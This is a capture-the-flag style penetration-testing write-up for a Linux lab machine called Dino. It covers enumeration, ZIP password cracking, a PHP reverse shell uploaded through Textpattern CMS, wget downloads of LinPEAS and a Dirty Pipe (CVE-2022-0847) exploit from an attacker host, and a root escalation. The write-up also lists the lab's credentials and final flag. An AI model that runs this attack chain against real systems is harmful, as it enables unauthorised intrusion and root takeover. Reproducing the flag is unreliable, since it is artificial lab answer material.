# DINO – Cybersecurity Lab

## 📌 Overview

Dino is a hands-on Linux penetration testing lab focused on network enumeration, web directory discovery, backup file analysis, password cracking, Content Management System (CMS) exploitation, reverse shell access, Linux privilege enumeration, and privilege escalation through the Dirty Pipe vulnerability (CVE-2022-0847).

The objective was to identify exposed services, discover a publicly accessible backup directory, extract credentials from a password-protected ZIP archive, obtain access to the Textpattern CMS, upload and execute a PHP reverse shell, gain initial access as the www-data user, investigate the Linux kernel version, identify the Dirty Pipe vulnerability, and obtain root access.

## 🎯 Objectives

- Identify open ports and running services.
- Perform network and service version enumeration.
- Discover hidden web directories using DIRB.
- Identify the Textpattern CMS installation.
- Enumerate the backup directory and discover ZIP archives.
- Extract password hashes using Zip2John.
- Crack ZIP archive passwords using John the Ripper.
- Extract valid Textpattern CMS credentials.
- Authenticate to the Textpattern administration panel.
- Prepare and upload a PHP reverse shell.
- Obtain initial shell access as www-data.
- Perform Linux privilege enumeration using LinPEAS.
- Identify the Linux kernel version.
- Search for kernel vulnerabilities using SearchSploit.
- Identify the Dirty Pipe vulnerability (CVE-2022-0847).
- Transfer and compile the exploit on the target.
- Perform privilege escalation through a vulnerable SUID binary.
- Obtain root access and retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
|---|---|
| Machine Name | Dino |
| Hostname | Dino |
| Target IP | 10.10.10.6 |
| Operating System | Linux (Ubuntu) |
| Domain | N/A |
| CMS Username | puppet |
| CMS Password | jgp4jnH7hVtA4Gu |
| ZIP Password | cassandra |
| Initial Access | Textpattern CMS File Upload |
| Initial Shell User | www-data |
| SSH Port | 2220 |
| Web Port | 9000 |
| Main Services | SSH, HTTP |
| Web Server | Apache 2.4.7 |
| CMS | Textpattern |
| Kernel Version | 5.11.0 |
| Privilege Escalation | Dirty Pipe (CVE-2022-0847) |
| Vulnerable SUID Binary | /usr/bin/passwd |
| Final Access | Root |

## 🛠️ Tools Used

- Nmap – Network and port scanning
- DIRB – Web directory enumeration
- Browser – Web application analysis
- Zip2John – ZIP password hash extraction
- John the Ripper – Password cracking
- Textpattern CMS – Web application administration
- PHP – Reverse shell preparation
- Netcat – Reverse shell listener
- Python3 – Interactive TTY shell upgrade
- LinPEAS – Linux privilege enumeration
- SearchSploit – Vulnerability research
- Dirty Pipe – Linux kernel privilege escalation analysis
- GCC – Exploit compilation
- Linux Commands – System and user enumeration

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Performed an Nmap scan against the target to identify open ports and running services.

```bash
nmap 10.10.10.6
```

Identified the following open ports:

| Port | Service | Version |
|---|---|---|
| 2220/TCP | SSH | OpenSSH 6.6.1p1 |
| 9000/TCP | HTTP | Apache 2.4.7 |

Finding:

- SSH was running on a non-standard port, 2220.
- Apache HTTP Server was running on port 9000.
- The web server did not display a page title in the service scan.

### 2. Web Directory Enumeration – DIRB

Performed directory enumeration against the web server:

```bash
dirb http://10.10.10.6:9000
```

Important findings:

- `/backup/` – Directory listing enabled.
- `/blog/` – Textpattern CMS installation.
- `/blog/files/` – CMS file directory.

The backup directory was identified as an interesting target because it exposed downloadable files.

### 3. Backup Directory Analysis

Accessed the backup directory:

```text
http://10.10.10.6:9000/backup/
```

Discovered a password-protected archive:

```text
dump.zip
```

Downloaded the archive for further analysis.

The ZIP archive contained a file named `password`, which required a password to extract.

### 4. ZIP Password Hash Extraction – Zip2John

Used Zip2John to extract the password hash from the archive:

```bash
zip2john dump.zip > dump_hash.txt
```

The extracted hash was saved for password auditing.

### 5. ZIP Password Cracking – John the Ripper

Used John the Ripper to recover the ZIP password:

```bash
john dump_hash.txt
```

Finding:

Successfully recovered the ZIP password:

```text
cassandra
```

Extracted the archive using the recovered password:

```bash
unzip dump.zip
```

The extracted file contained the following credentials:

```text
Username: puppet
Password: jgp4jnH7hVtA4Gu
```

These credentials were used to access the Textpattern CMS administration panel.

### 6. Textpattern CMS Authentication

Accessed the blog directory:

```text
http://10.10.10.6:9000/blog/
```

Identified the application as Textpattern CMS.

Used the recovered credentials to authenticate to the CMS administration panel:

```text
Username: puppet
Password: jgp4jnH7hVtA4Gu
```

Successfully obtained access to the Textpattern administration interface.

### 7. PHP Reverse Shell Preparation

Prepared a PHP reverse shell using the Pentestmonkey PHP reverse shell script.

Configured the reverse shell with:

- Attacker IP address.
- Listening port.

The reverse shell was prepared to establish a connection from the target machine back to Kali Linux.

### 8. Reverse Shell Upload – Textpattern CMS

Navigated to the Files section in the Textpattern administration panel.

Uploaded the prepared PHP reverse shell.

The uploaded file became accessible through:

```text
http://10.10.10.6:9000/blog/files/shell.php
```

This provided a way to trigger the reverse shell from the web server.

### 9. Initial Shell Access – Netcat

Started a Netcat listener on the Kali machine using the configured listening port:

```bash
nc -lvnp 9000
```

Accessed the uploaded PHP reverse shell through the browser.

Finding:

- Successfully received a reverse shell connection.
- Obtained initial shell access as `www-data`.
- Identified the target hostname as Dino.
- Discovered a user named `jenny` under `/home`.

### 10. Linux Privilege Enumeration – LinPEAS

Transferred LinPEAS to the target machine for privilege enumeration.

Downloaded the script:

```bash
wget http://10.0.0.64/linpeas.sh
```

Provided execute permissions:

```bash
chmod +x linpeas.sh
```

Executed LinPEAS:

```bash
./linpeas.sh
```

Finding:

- Identified the Linux kernel version.
- Enumerated the operating system and system environment.
- Discovered available system utilities and potential privilege escalation opportunities.

The kernel version became an important finding for further vulnerability research.

### 11. Kernel Vulnerability Research – SearchSploit

Based on the identified Linux kernel version, searched for relevant kernel vulnerabilities.

Used SearchSploit:

```bash
searchsploit 50808.c
```

Identified the following vulnerability:

```text
Linux Kernel 5.8–5.16.11 – Local Privilege Escalation (Dirty Pipe)
```

Vulnerability information:

- Vulnerability Name: Dirty Pipe
- CVE: CVE-2022-0847
- Affected Component: Linux Kernel
- Target Kernel: 5.11.0

The identified kernel version matched the affected version range.

### 12. Dirty Pipe Exploit Transfer

Copied the identified exploit source code to the working directory and hosted it using a local HTTP server.

Started the HTTP server on Kali:

```bash
python3 -m http.server 80
```

Downloaded the exploit source code onto the target:

```bash
wget http://10.0.0.64/50808.c
```

The exploit source file was successfully transferred to the target machine.

### 13. Dirty Pipe Exploit Compilation

Attempted to compile the downloaded exploit using GCC:

```bash
gcc 50808.c -o exploit
```

The initial compilation produced errors related to C99 variable declaration syntax.

Recompiled the source using the C99 standard:

```bash
gcc -std=c99 50808.c -o exploit
```

Finding:

- Successfully compiled the exploit.
- Generated an executable named `exploit`.

### 14. Privilege Escalation – Dirty Pipe

Executed the compiled exploit against the SUID binary:

```bash
./exploit /usr/bin/passwd
```

Finding:

- The exploit successfully hijacked the SUID binary.
- A root shell was spawned.
- The exploit restored the SUID binary after execution.

This demonstrated successful privilege escalation through the Dirty Pipe vulnerability.

### 15. Root Access Verification

Verified the current user identity:

```bash
whoami
```

Output:

```text
root
```

Successfully obtained root-level access to the Dino machine.

### 16. Final Flag Discovery

Upgraded the shell to a fully interactive TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Navigated to the root user's directory:

```bash
cd /root
```

Listed the available files:

```bash
ls
```

Retrieved the final flag:

```bash
cat flag.txt
```

**Final Flag:**

```text
f33d3d62f1a35a72ab444fc7aee266b2
```

The final flag was successfully retrieved.

## 📸 Screenshots

Recommended evidence to include in the GitHub repository:

1. Nmap port scan and service version detection.
2. DIRB directory enumeration.
3. Backup directory listing.
4. dump.zip discovery.
5. Zip2John hash extraction.
6. John the Ripper password cracking.
7. ZIP archive extraction.
8. Recovered Textpattern credentials.
9. Textpattern CMS login page.
10. Successful CMS authentication.
11. PHP reverse shell preparation.
12. Textpattern Files section.
13. PHP reverse shell upload.
14. Uploaded shell.php file.
15. Netcat listener.
16. Successful reverse shell connection.
17. Initial www-data shell access.
18. LinPEAS execution.
19. Linux kernel version identification.
20. SearchSploit Dirty Pipe result.
21. Dirty Pipe exploit transfer.
22. GCC compilation error.
23. Successful C99 exploit compilation.
24. Dirty Pipe exploit execution.
25. Root shell verification.
26. Final flag discovery.

## 📚 Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Service Version Detection
- Web Directory Enumeration
- Backup File Discovery
- ZIP Password Hash Extraction
- John the Ripper
- Password Auditing
- Textpattern CMS Enumeration
- CMS Authentication
- PHP Reverse Shell
- File Upload Analysis
- Netcat Listener Configuration
- Reverse Shell Establishment
- Linux User Enumeration
- LinPEAS
- Linux Kernel Vulnerability Research
- SearchSploit
- Dirty Pipe Vulnerability (CVE-2022-0847)
- GCC Compilation
- SUID Binary Analysis
- Linux Privilege Escalation
- Root Access Verification
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
|---|---|
| Exposed backup directory | May expose sensitive backup files. |
| Directory listing enabled | Allows unauthorized browsing of directory contents. |
| Weak ZIP archive password | May allow unauthorized access to stored credentials. |
| Exposed Textpattern CMS administration | Provides an attack surface for unauthorized access. |
| Unrestricted CMS file upload | May allow malicious PHP file uploads and remote code execution. |
| Vulnerable Linux kernel | Dirty Pipe may allow local privilege escalation. |
| Vulnerable SUID binary exploitation | May result in unauthorized root-level access. |

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security
